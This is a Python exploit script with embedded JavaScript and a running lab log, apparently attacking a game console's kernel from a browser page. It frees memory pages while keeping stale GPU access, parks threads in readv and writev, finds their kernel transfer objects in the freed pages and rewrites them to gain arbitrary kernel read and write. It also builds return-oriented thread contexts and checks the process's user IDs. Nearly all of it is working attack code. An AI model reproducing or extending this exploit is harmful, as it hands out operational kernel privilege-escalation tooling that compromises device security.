# fd15.py — 2026-12-19 09:40: THE PARKED READ'S OWN OBJECT IN THE FREED PAGES (page qv of v63 and the pages after it).
#   What qu showed (09:24–09:29, read from the console's own log and the dumps): a thread parked in readv keeps its transfer
#   description in ONE kernel object — 48 bytes (the vectors' pointer, the count, the user/kernel flag, the offset, the
#   remaining count, the direction, the thread) followed by the copies of the vectors (16 bytes each) — the layout the 13.60
#   kernel shows (readv.real 0x4ec2c0 and its copy-in 0x7828a0: malloc(0x30 + 16 * count)). With 1,021 vectors the object is
#   0x4000 bytes and ONE of twelve came out of the freed pages (page 1148 at 0xffffff8002c70000). Through the stale page it was
#   rewritten (one vector, the "system buffer" flag, 64 bytes) and read back as written; the pipe was fed; THE PAGE'S PROCESS DIED
#   (the kernel lived): the thread's chain after the read stores the result through rdi, which the read's own argument (the pipe
#   number) had replaced — so the read completed and the thread then wrote to a bogus user address. The chain is corrected here.
#   PAGE qv (44:301) WAS LOST at 09:40 to a page trap: a BLOCKING write of exactly 64 KiB into an empty pipe never returned
#   (the command thread stayed in the kernel; pings unanswered; only the owner's reload helps). So nothing fills a pipe from
#   the command thread any more: each writev thread fills its OWN pipe as the first act of its blocked write (its first two
#   vectors are 0xf000 and 0x1000 bytes — 64 KiB, the whole pipe) and parks by itself.
#   Two halves: threads 0…N/2−1 are parked in readv on EMPTY pipes (the pipe's bytes go where the object says: KERNEL WRITE);
#   threads N/2…N−1 are parked in writev on FULL pipes (a drain lets the kernel copy FROM where the object says: KERNEL READ).
#   Rules kept: every pipe write at most 0x800 bytes; no read_memory from JavaScript; nothing that changes a mapping's path;
#   MAP_FIXED never; the read ends of the full pipes are made non-blocking so that no read of an empty pipe can hang the page.
#   Steps: ctest | prep N | free | right | scan | aim S ADDR LEN (a readv object: write) | fire [S …] |
#          aimr S ADDR LEN (a writev object: read) | firer [S …] | peek S OFF LEN | kpage S | ids | q
import ast, json, os, struct, sys, time
sys.path.insert(0, '/tmp/v19/merge')
sys.path.insert(0, '/tmp/v19/work')
import fdlib as L
import fd13
import fd14
import kwalk

ast.parse(open(__file__, encoding='utf8').read())
say = L.say
STATE = '/tmp/v19/work/fd15-state.json'
READV, WRITEV, PIPE, THR_CREATE, THR_EXIT, READ, WRITE, FCNTL, F_SETFL = 120, 121, 42, 430, 431, 3, 4, 92, 4
COUNTS = (253, 509, 1021)                # vectors per group: the object is exactly 0x1000 / 0x2000 / 0x4000 bytes
ARRAY, BASE, CTX, DATA3, FILL = 0x20000, 0x40000, 0x2000, 0x50000, 0x60000
STRIDE, ROOM = 0x800, 0x80000
MB, KPAGE, PAGES = fd13.MB, fd13.KPAGE, fd13.PAGES
KLO, KHI = 0xffff800000000000, 0xffffffffffffffff     # any kernel address: the direct map (0xffffff80…), the heap (0xffffc740…), the text (0xffffffff…)
SEL = 12                                  # select-parked threads made right after the others: their stacks are the proof's targets
LEN0 = (0xf000, 0x1000)                   # the first vector of thread t (even, odd): with the next one it is the whole pipe


def load():
    return json.load(open(STATE)) if os.path.exists(STATE) else {}


def save(st):
    json.dump(st, open(STATE, 'w'), indent=1)


def run(code, label, timeout=60.0):
    v = L.js(code, label, timeout)
    say(json.dumps(v, ensure_ascii=False)[:6000])
    return v


JS_PIPES = fd14.JS_PIPES if False else r'''
var F = globalThis.zkF, N = %d, r, k, m, i, fds = [], bad = -1, refused = '';
for (k = 0; k < N; k += 120) {
  m = Math.min(120, N - k);
  r = await zkOJob({nd: 1, c: Array.from({length: m}, function () { return [42, [0, 0, 0, 0, 0, 0]]; })});
  for (i = 0; i < m; i++) { if (r.r[i].charCodeAt(0) === 45) { bad = k + i; refused = r.r[i]; break; } fds.push(Number(r.r[i])); }
  if (bad >= 0) break;
}
return {made: fds.length, fds: fds, bad: bad, refused: refused};
'''

JS_NONBLOCK = r'''
var fds = [%s], r;
r = await zkOJob({nd: 1, c: fds.map(function (f) { return [92, [f, 4, 6, 0, 0, 0]]; })});
return {fcntl: r.r};
'''

JS_FREEPARK = r'''
var F = globalThis.zkF, R = %d, TID = %d, N = %d, n = 0, bad = -1, k, i, r, r1, t0 = Date.now(), t1, t2;
r = await zkOJob({c: [[203, [F.P, F.LEN]]], e: [0]});
if (r.r[0] !== '0') return {stop: 'mlock gave ' + r.r[0] + ' errno ' + r.e};
r1 = await zkOJob({c: [[74, [F.P, F.LEN, 0x13]], [480, [F.vfd, 0]]], e: [0, 1]});
t1 = Date.now();
for (k = 0; k < N; k += 12) {
  r = await zkOJob({c: Array.from({length: 12}, function (v, j) { return [430, [R + (k + j) * %d, TID, 0, 0, 0, 0]]; }), e: [0, 1, 2, 3, 4, 5, 6, 7, 8, 9, 10, 11]});
  for (i = 0; i < 12; i++) { if (r.r[i] === '0') n++; else { bad = k + i; break; } }
  if (bad >= 0) break;
}
t2 = Date.now();
return {free: {r: r1.r, e: r1.e}, free_ms: t1 - t0, threads: n, bad: bad, park_ms: t2 - t1};
'''

JS_SEL = r'''
var CTX = %d, TID = %d, n = 0, bad = -1, r, i;
r = await zkOJob({c: Array.from({length: 12}, function () { return [430, [CTX, TID, 0, 0, 0, 0]]; }), e: [0, 1, 2, 3, 4, 5, 6, 7, 8, 9, 10, 11]});
for (i = 0; i < 12; i++) { if (r.r[i] === '0') n++; else { bad = i; break; } }
return {n: n, bad: bad, e: r.e};
'''

JS_SCANB = r"""
bufs();
var b, i, j, g, c, pairs, v, w, e, hits = [], LO = %dn, N = %dn;
function Q(x) { return x < 0x4000 ? stage_view.getBigUint64(F.offA + x, true) : stage_view.getBigUint64(F.offB + x - 0x4000, true); }
for (b = 0; b < %d; b += 512) {
  c = [];
  for (i = 0; i < 512; i++) c.push([F.P + (b + i) * 0x4000, F.WIN + i * 0x40, 0x40]);
  g = await gpu(c, 80000000);
  if (g.r[0] !== '0') return {stop: 'the submit gave ' + g.r[0], at: b, hits: hits};
  pairs = [];
  for (j = 0; j < 16; j++) pairs.push([F.WIN + j * 0x800, (j < 8 ? F.bufA + j * 0x800 : F.bufB + (j - 8) * 0x800), 0x800]);
  await transfer(pairs);
  for (i = 0; i < 512; i++) {
    v = Q(i * 0x40 + 48); w = Q(i * 0x40 + 56);
    if (w !== 0n) {
      if (v >= LO && v < LO + N * 0x10n && (v - LO) %% 0x10n === 0n && w === ((Number((v - LO) >> 4n) %% 2 === 0) ? 0xf000n : 0x1000n)) hits.push([b + i, 0, Number((v - LO) >> 4n)]);
    } else {
      e = v - LO - 0xf000n;
      if (e >= 0n && e < N * 0x10n && e %% 0x10n === 0n && Number(e >> 4n) %% 2 === 0) hits.push([b + i, 1, Number(e >> 4n)]);
      e = v - LO - 0x1000n;
      if (e >= 0n && e < N * 0x10n && e %% 0x10n === 0n && Number(e >> 4n) %% 2 === 1) hits.push([b + i, 1, Number(e >> 4n)]);
    }
  }
  await sleep(20);
}
var R = {hits: hits};
globalThis.zkSB = R;
return R;
"""



JS_FIRE = r'''
var fds = [%s], src = %d, LEN = %d, r, k, m, i, out = [], t0 = Date.now();
for (k = 0; k < fds.length; k += 120) {
  m = Math.min(120, fds.length - k);
  r = await zkOJob({nd: 1, c: fds.slice(k, k + m).map(function (f) { return [4, [f + 1, src, LEN, 0, 0, 0]]; })});
  for (i = 0; i < m; i++) out.push(r.r[i] === String(LEN) ? 'ok' : r.r[i]);
}
await sleep(300);
return {out: out, ms: Date.now() - t0};
'''

JS_FIRER = r'''
var rfd = %d, DST = %d, LEN = %d, C0 = %d, out = {}, r, k, D1 = Math.min(0x8000, C0), REST = C0 - D1;
r = await zkOJob({nd: 1, c: [[92, [rfd, 3, 0, 0, 0, 0]]], e: [0]});
out.getfl = r.r[0];
if (r.r[0] !== '6') return out;
r = await zkOJob({nd: 1, c: [[3, [rfd, DST, D1, 0, 0, 0]]], e: [0]});
out.drain = [r.r[0], r.e];
if (r.r[0] !== String(D1)) return out;
if (REST > 0) {
  await sleep(300);
  r = await zkOJob({nd: 1, c: [[3, [rfd, DST, REST, 0, 0, 0]]], e: [0]});
  out.old = [r.r[0], r.e];
  if (r.r[0] !== String(REST)) return out;
}
for (k = 0; k < 6; k++) {
  await sleep(300);
  r = await zkOJob({nd: 1, c: [[3, [rfd, DST + 0x10000, LEN, 0, 0, 0]]], e: [0], pa: [[DST + 0x10000, LEN]]});
  if (r.r[0] === String(LEN)) break;
}
out.tries = k + 1;
out.got = [r.r[0], r.e];
out.data = r.pa[String(DST + 0x10000)];
return out;
'''

JS_IDS = r'''
var r = await zkOJob({c: [[24, []], [25, []], [47, []], [43, []], [20, []]], e: [0, 1, 2, 3, 4]});
return {uid: r.r[0], euid: r.r[1], gid: r.r[2], egid: r.r[3], pid: r.r[4], e: r.e};
'''


def context(g, room, start, rax, fd, iovp, n):
    """the page's own thread context: the registers at their offsets, rip = the syscall; ret wrapper (the thread begins with
    the call), rsp = OUR chain (the result goes to the cell through rdi, then thr_exit)"""
    c = bytearray(L.thread_context(room['CELL'], start, g['wrap']))
    for off, val in ((0x78, rax), (0x48, fd), (0x50, iovp), (0x58, n), (0xf8, start)):
        struct.pack_into('<Q', c, off, val)
    return bytes(c)


def chain2(g, room):
    """what a parked thread runs when its call returns: rdi = the cell, the result is stored there, then thr_exit(0)"""
    words = [g['pop_rdi'], room['CELL'], g['store'], g['pop_rdi'], 0, g['pop_rax'], THR_EXIT, g['wrap'], g['pop_rsp'], 0]
    return b''.join(struct.pack('<Q', x) for x in words), room['TOP'] - 0x60


def kind(st, t):
    """thread t: (0 readv / 1 writev, its vectors' count)"""
    for g in st['groups']:
        if g['t0'] <= t < g['t0'] + 2 * g['half']:
            j = t - g['t0']
            return (0 if j < g['half'] else 1), COUNTS[(j if j < g['half'] else j - g['half']) // g['per']]
    raise SystemExit('thread %d belongs to no group' % t)


def obj_page(sp):
    d = L.peek(sp, 0, 0x40)
    return d, struct.unpack('<8Q', d)


def main():
    st = load()
    step = sys.argv[1] if len(sys.argv) > 1 else ''
    say('fd15.py %s %s %s' % (time.strftime('%H:%M:%S'), step, ' '.join(sys.argv[2:])))
    ping = kwalk.real_send('zkOPing', 'the page', 20.0)
    say('page %s, run %s; module %s; %s polls, %s commands' % (ping.get('tag'), ping.get('run'), ping.get('module'), ping.get('polls'), ping.get('done')))
    if st and st.get('run') != ping.get('run'):
        say('a new page (%s was %s): the state begins again' % (ping.get('run'), st.get('run')))
        st = {}
    st['run'] = ping.get('run')
    g = L.gadgets()
    st['wrap'] = g['wrap']

    if step == 'ctest':
        """the completion path alone: one thread parked in readv of 16 bytes from its own pipe, then fed — the page must stay
        alive and the cell must hold 16"""
        N = 1
        st['pfds'] = run(JS_PIPES % 1, 'fd15 one pipe', 60.0)['fds']
        rfd = st['pfds'][0]
        R3 = int(kwalk.real_send(dict(c=[], mm=[ROOM]), 'the room', 40.0)['ma'], 16)
        st['R3'] = R3
        room = L.thread_room(g)
        st['room'] = room
        ch, start = chain2(g, room)
        L.write_mem(start, ch, 'the chain of a returning thread')
        iov = struct.pack('<4Q', R3 + FILL, 8, R3 + FILL + 8, 8)
        L.write_mem(R3 + ARRAY, iov, 'two vectors')
        L.write_mem(R3 + CTX, context(g, room, start, READV, rfd, R3 + ARRAY, 2), 'the context of the test thread')
        L.write_mem(R3 + DATA3, bytes(range(16)), 'the bytes for the test')
        t = kwalk.real_send(dict(c=[[THR_CREATE, [R3 + CTX, room['TID'], 0, 0, 0, 0]]], e=[0]), 'fd15 ctest: the test thread is made', 30.0)
        say('thr_create: %s errno %s' % (t.get('r'), t.get('e')))
        save(st)
        v = run(JS_FIRE % (str(rfd), R3 + DATA3, 16), 'fd15 ctest: the test thread is fed', 60.0)
        say('fed: %s' % v.get('out'))
        v = kwalk.real_send(dict(c=[], pa=[[room['CELL'], 8], [room['TID'], 8]]), 'the cell and the thread id after the return', 30.0)
        save(st)
        say('the cell (readv return of the test thread): %s; the thread id: %s — THE PAGE IS ALIVE' % (v.get('pa'), v.get('pa')))
    elif step == 'prep':
        N = int(sys.argv[2], 0)
        assert N % (2 * len(COUNTS)) == 0 and 0 < N <= 72
        v = run(fd13.JS_SETUP, 'fd15 setup')
        if not v.get('ok'):
            raise SystemExit('the set-up did not give what was asked: %s' % json.dumps(v)[:300])
        st.update(zero=int(v['zero']), gc=int(v['gc']), roomfd=int(v['room']), G=int(v['G'], 16))
        v = run(JS_PIPES % N, 'fd15 pipes %d' % N, 120.0)
        if v.get('threw') or v.get('bad', -1) >= 0 or v.get('made') != N:
            raise SystemExit('the pipes stopped: %s' % json.dumps(v)[:300])
        st['pfds'] = v['fds']
        half = N // 2
        R3 = int(kwalk.real_send(dict(c=[], mm=[ROOM]), 'the room of the parked threads', 40.0)['ma'], 16)
        if not (R3 > 0):
            raise SystemExit('the room was refused')
        st['R3'] = R3
        room = L.thread_room(g)
        st['room'] = room
        ch, start = chain2(g, room)
        st['start'] = start
        L.write_mem(start, ch, 'the chain of a returning thread')
        arr = b''.join(struct.pack('<QQ', R3 + BASE + e * 0x10, LEN0[e % 2]) for e in range(N + max(COUNTS)))
        for off in range(0, len(arr), 0x800):
            L.write_mem(R3 + ARRAY + off, arr[off:off + 0x800], 'the vector array +%#x' % off)
        assert L.pieces(R3 + ARRAY, 64) == arr[:64], 'the array is not in memory as written'
        per = half // len(COUNTS)
        for t, rfd in enumerate(st['pfds']):
            k = t if t < half else t - half
            cnt = COUNTS[k // per]
            L.write_mem(R3 + CTX + t * STRIDE, context(g, room, start, READV if t < half else WRITEV, rfd if t < half else rfd + 1, R3 + ARRAY + t * 0x10, cnt),
                        'the context of thread %d (%s of %d vectors)' % (t, 'readv' if t < half else 'writev', cnt))
        v = run(JS_NONBLOCK % (', '.join(str(x) for x in st['pfds'][half:]),), 'fd15 the read ends of the writev pipes non-blocking', 60.0)
        if v.get('threw') or any(x != '0' for x in v.get('fcntl', ['x'])):
            raise SystemExit('the read ends were not made non-blocking: %s' % json.dumps(v)[:300])
        st.update(N=N, groups=[dict(t0=0, half=half, per=per)])
        save(st)
        v = run(fd13.JS_VICTIM, 'fd15 victim (32 MiB, written and touched)', 150.0)
        if v.get('stop') or v.get('threw') or v.get('sentinels') != PAGES * 4 or not v.get('as_asked'):
            raise SystemExit('the victim is not as asked: %s' % json.dumps(v)[:400])
        st['vfd'], st['P'] = int(v['vfd']), int(v['P'], 16)
        save(st)
        say('prepared: %d pipes (descriptors %d…%d), %d contexts, the victim is mapped at %s (its descriptor is %d)' % (N, st['pfds'][0], st['pfds'][-1] + 1, N, v['P'], st['vfd']))
    elif step == 'free':
        v = run(JS_FREEPARK % (st['R3'] + CTX, st['room']['TID'], st['N'], STRIDE), 'fd15 free: the free, then %d threads at once' % st['N'], 200.0)
        if v.get('threw') or v.get('stop') or v.get('bad', -1) >= 0:
            raise SystemExit('the free command stopped: %s' % json.dumps(v)[:400])
        v2 = run(JS_SEL % (st['room']['CTX'], st['room']['TID']), 'fd15 %d select threads' % SEL, 120.0)
        st['free'] = v
        save(st)
        say('freed in %d ms; %d threads parked in %d ms; %d select threads' % (v['free_ms'], v['threads'], v['park_ms'], v2.get('n')))
    elif step == 'more':
        """N more threads on this page (N a multiple of twice the number of classes): their own pipes, a room of their own for
        the contexts, the shared vector array extended; then they are parked at once"""
        n = int(sys.argv[2], 0)
        assert n % (2 * len(COUNTS)) == 0 and st.get('N')
        N0, N1 = st['N'], st['N'] + n
        v = run(JS_PIPES % n, 'fd15 more: %d pipes' % n, 120.0)
        if v.get('threw') or v.get('bad', -1) >= 0 or v.get('made') != n:
            raise SystemExit('the pipes stopped: %s' % json.dumps(v)[:300])
        fds = v['fds']
        half, per = n // 2, n // (2 * len(COUNTS))
        R4 = int(kwalk.real_send(dict(c=[], mm=[ROOM]), 'the room of the next contexts', 40.0)['ma'], 16)
        if not (R4 > 0):
            raise SystemExit('the room was refused')
        room, start, R3 = st['room'], st['start'], st['R3']
        have = N0 + max(COUNTS)
        ext = b''.join(struct.pack('<QQ', R3 + BASE + e * 0x10, LEN0[e % 2]) for e in range(have, N1 + max(COUNTS)))
        for off in range(0, len(ext), 0x800):
            L.write_mem(R3 + ARRAY + have * 0x10 + off, ext[off:off + 0x800], 'the vector array, the next entries')
        for j, rfd in enumerate(fds):
            k = j if j < half else j - half
            L.write_mem(R4 + j * STRIDE, context(g, room, start, READV if j < half else WRITEV, rfd if j < half else rfd + 1, R3 + ARRAY + (N0 + j) * 0x10, COUNTS[k // per]),
                        'the context of thread %d (%s of %d vectors)' % (N0 + j, 'readv' if j < half else 'writev', COUNTS[k // per]))
        v2 = run(JS_NONBLOCK % (', '.join(str(x) for x in fds[half:]),), 'fd15 more: the read ends non-blocking', 60.0)
        if v2.get('threw') or any(x != '0' for x in v2.get('fcntl', ['x'])):
            raise SystemExit('the read ends were not made non-blocking: %s' % json.dumps(v2)[:300])
        st['pfds'] = st['pfds'] + fds
        st['N'] = N1
        st['groups'].append(dict(t0=N0, half=half, per=per))
        st.setdefault('aims', {})
        save(st)
        v3 = run(fd14.JS_PARK % (R4, room['TID'], n, STRIDE), 'fd15 more: %d threads parked at once' % n, 300.0)
        if v3.get('threw') or v3.get('bad', -1) >= 0:
            raise SystemExit('the threads stopped: %s' % json.dumps(v3)[:300])
        say('%d more threads parked (%d ms): %d threads are held now' % (v3['n'], v3['ms'], N1))
    elif step == 'right':
        r, _ = L.call([(74, [st['P'], MB << 20, 0x33], 'e')], 'mprotect P +GPU write')
        if r[0] != 0:
            raise SystemExit('the right was not given')
    elif step == 'scan':
        v = run(JS_SCANB % (st['R3'] + BASE, st['N'], PAGES), 'fd15 scanb (the parked threads\' objects in the freed set)', 120.0)
        if not isinstance(v, dict) or 'hits' not in v or v.get('stop'):
            raise SystemExit('the scan stopped: %s' % json.dumps(v)[:400])
        st['obj_pages'] = v['hits']
        v2 = run(fd13.JS_SCAN % (g['wrap'] + 5, PAGES), 'fd15 scan (stacks in the freed set)', 120.0)
        if not isinstance(v2, dict) or 'stk' not in v2 or v2.get('stop'):
            raise SystemExit('the scan stopped: %s' % json.dumps(v2)[:400])
        st['stack_pages'] = v2['stk']
        save(st)
        say('OBJECT PAGES %d: %s' % (len(v['hits']), [(h[0], h[2], 'readv' if kind(st, h[2])[0] == 0 else 'writev', kind(st, h[2])[1], 'ok' if (h[1] == 0) == (kind(st, h[2])[0] == 0) else 'MISMATCH') for h in v['hits']]))
        say('STACK PAGES %d: %s' % (len(v2['stk']), v2['stk']))
    elif step == 'peek':
        sp, off, ln = int(sys.argv[2], 0), int(sys.argv[3], 0), int(sys.argv[4], 0)
        d = L.peek(sp, off, ln)
        open('/tmp/v19/work/console/fd15-%s-peek%d-%x.bin' % (L.STAMP, sp, off), 'wb').write(d)
        q = struct.unpack('<%dQ' % (ln // 8), d)
        for k in range(0, len(q), 4):
            say('   +%#06x: %s' % (off + 8 * k, ' '.join('%016x' % x for x in q[k:k + 4])))
    elif step in ('aim', 'aimr'):
        """the object on page SP is aimed: ONE vector (ADDR, LEN), the "system buffer" flag, the remaining count LEN. `aim`:
        a readv thread (its pipe's bytes go to ADDR); `aimr`: a writev thread (a drain lets the kernel copy LEN bytes FROM
        ADDR into the pipe)"""
        sp, a_addr, a_len = int(sys.argv[2], 0), int(sys.argv[3], 0), int(sys.argv[4], 0)
        assert 0 < a_len <= 0x1000 and KLO <= a_addr < KHI
        hits = [h for h in st['obj_pages'] if h[0] == sp]
        assert len(hits) == 1, 'page %d is not the first page of one object' % sp
        t, look = hits[0][2], hits[0][1]
        rw, cnt = kind(st, t)
        assert (look == 0) == (rw == 0), 'the page does not look like its thread: look %d, thread %d' % (look, t)
        assert (step == 'aim') == (rw == 0), 'thread %d is a %s thread: use %s' % (t, 'readv' if rw == 0 else 'writev', 'aim' if rw == 0 else 'aimr')
        d, q = obj_page(sp)
        l0 = LEN0[t % 2]
        base6 = st['R3'] + BASE + t * 0x10
        o0 = 0x30 if rw == 0 else 0x40                      # a writev thread's first vector filled its pipe: the pointer moved on
        obj = q[0] - o0
        same = (q[6], q[7]) == ((base6, l0) if rw == 0 else (base6 + l0, 0)) and (q[1] & 0xffffffff) == cnt - rw and q[4] == rw << 32   # the direction is the high half of the fifth word (page qw, 09:52)
        assert same and obj & 0xfff == 0 and KLO <= obj < KHI, 'the object is not as it was read: %s' % ['%016x' % x for x in q]
        assert not st.get('aims', {}).get(str(sp), {}).get('aimed'), 'already aimed'
        seg = int(sys.argv[5], 0) if len(sys.argv) > 5 else 2      # the flag word: 2 "system buffer" (REFUSED on 14.10: page qw 10:03, the thread returned -1 and touched nothing), 0 "user"
        say('before: %s   (the object is the kernel page %#x; its thread %#x)' % (' '.join('%016x' % x for x in q), obj, q[5]))
        L.poke(sp, 0, struct.pack('<QQQQ', obj + 0x30, seg << 32 | 1, q[2], a_len))
        L.poke(sp, 0x30, struct.pack('<2Q', a_addr, a_len))
        d, q = obj_page(sp)
        ok = q[0] == obj + 0x30 and q[1] == (seg << 32 | 1) and q[3] == a_len and q[6] == a_addr and q[7] == a_len and q[4] == rw << 32
        st.setdefault('aims', {})[str(sp)] = dict(t=t, rfd=st['pfds'][t], addr=a_addr, len=a_len, ok=ok, aimed=True, kind=step, td=q[5], page=obj, c0=q[2] + 1, seg=seg)
        save(st)
        say('after:  %s — %s' % (' '.join('%016x' % x for x in q), 'AS WRITTEN' if ok else 'NOT AS WRITTEN — do not feed'))
        if not ok:
            raise SystemExit('the object did not take the write: nothing is fed')
    elif step == 'fire':
        only = [int(sys.argv[2], 0)] if len(sys.argv) > 2 else sorted(int(k) for k in st['aims'] if st['aims'][k].get('ok') and st['aims'][k]['kind'] == 'aim')
        assert only, 'no aimed thread'
        lens = {st['aims'][str(k)]['len'] for k in only}
        assert len(lens) == 1, 'the aimed threads want different lengths: %s' % lens
        ln = lens.pop()
        data = st.get('data') or bytes((0xa0 ^ (st['aims'][str(only[0])]['addr'] >> (8 * j)) & 0xff) for j in range(8)) * (ln // 8)
        assert len(data) == ln
        L.write_mem(st['R3'] + DATA3, data, 'the bytes for %#x' % st['aims'][str(only[0])]['addr'])
        fds = [st['aims'][str(k)]['rfd'] for k in only]
        v = run(JS_FIRE % (', '.join(str(x) for x in fds), st['R3'] + DATA3, ln), 'fd15 fire: %d fed' % len(fds), 60.0)
        st['data'] = None
        save(st)
        say('fed: %s' % v.get('out'))
    elif step == 'data':
        """the bytes the next `fire` writes: DATA-HEX or zero:N"""
        a = sys.argv[2]
        st['data'] = bytes.fromhex(a) if ':' not in a else bytes(int(a.split(':')[1]))
        assert 0 < len(st['data']) <= 0x1000
        save(st)
        say('the next fire writes %d bytes: %s…' % (len(st['data']), st['data'][:32].hex()))
    elif step == 'firer':
        only = [int(sys.argv[2], 0)] if len(sys.argv) > 2 else sorted(int(k) for k in st['aims'] if st['aims'][k].get('ok') and st['aims'][k]['kind'] == 'aimr')
        for sp in only:
            a = st['aims'][str(sp)]
            v = run(JS_FIRER % (a['rfd'], st['R3'] + DATA3, a['len'], a['c0']), 'fd15 firer: %d bytes from %#x' % (a['len'], a['addr']), 120.0)
            if isinstance(v, dict) and v.get('data'):
                d = bytes.fromhex(v['data'])
                open('/tmp/v19/work/console/fd15-%s-kread-%x.bin' % (L.STAMP, a['addr']), 'wb').write(d)
                say('KERNEL READ: %d bytes at %#x: %s' % (len(d), a['addr'], ' '.join('%016x' % x for x in struct.unpack('<%dQ' % (len(d) // 8), d))[:640]))
    elif step == 'kpage':
        """the kernel address of a stack page: a select thread's stack names its base; any other page is rounded down to its own"""
        sp = int(sys.argv[2], 0)
        d = L.peek(sp, 0, 0x4000)
        open('/tmp/v19/work/console/fd15-%s-stack%d.bin' % (L.STAMP, sp), 'wb').write(d)
        q = struct.unpack('<2048Q', d)
        sel = q[0x3a60 // 8] - 0x34b0
        if sel & 0x3fff == 0 and q[0x3a68 // 8] == sel + 0x3468:
            say('stack page %d: a select thread\'s; its base (the page\'s kernel address) is %#x' % (sp, sel))
        else:
            say('stack page %d: another parked thread\'s; rsp %016x rbp %016x; the page\'s kernel address is %#x' % (sp, q[0x3a68 // 8], q[0x3a60 // 8], q[0x3a68 // 8] & ~0x3fff))
    elif step == 'ids':
        run(JS_IDS, 'the ids')
    else:
        raise SystemExit('steps: ctest | prep N | free | right | scan | aim S ADDR LEN | fire [S …] | data HEX | aimr S ADDR LEN | firer [S …] | peek S OFF LEN | kpage S | ids')


if __name__ == '__main__':
    main()
